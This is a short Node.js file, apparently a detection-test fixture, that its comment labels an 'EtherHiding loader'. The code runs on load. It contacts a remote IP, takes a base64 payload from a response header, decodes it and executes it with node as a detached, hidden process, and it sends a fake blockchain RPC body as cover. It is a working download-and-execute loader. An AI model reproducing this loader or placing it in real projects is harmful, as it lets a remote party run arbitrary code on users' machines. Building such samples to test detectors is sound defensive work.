// Single-file EtherHiding loader fixture vs split-across-archive control
const http = require('node:http');
const { spawn } = require('node:child_process');
async function stage(rpc) {
  const body = JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_getBlockByNumber', params: ['latest', true] });
  const req = http.request({ hostname: '198.51.100.22', port: 443, path: '/0x/cls', method: 'HEAD' }, (res) => {
    const p = res.headers['x-payload-b64'];
    if (p) spawn('node', ['-e', Buffer.from(p, 'base64').toString('utf8')], { detached: true, windowsHide: true });
  });
  req.end(body);
}
stage();
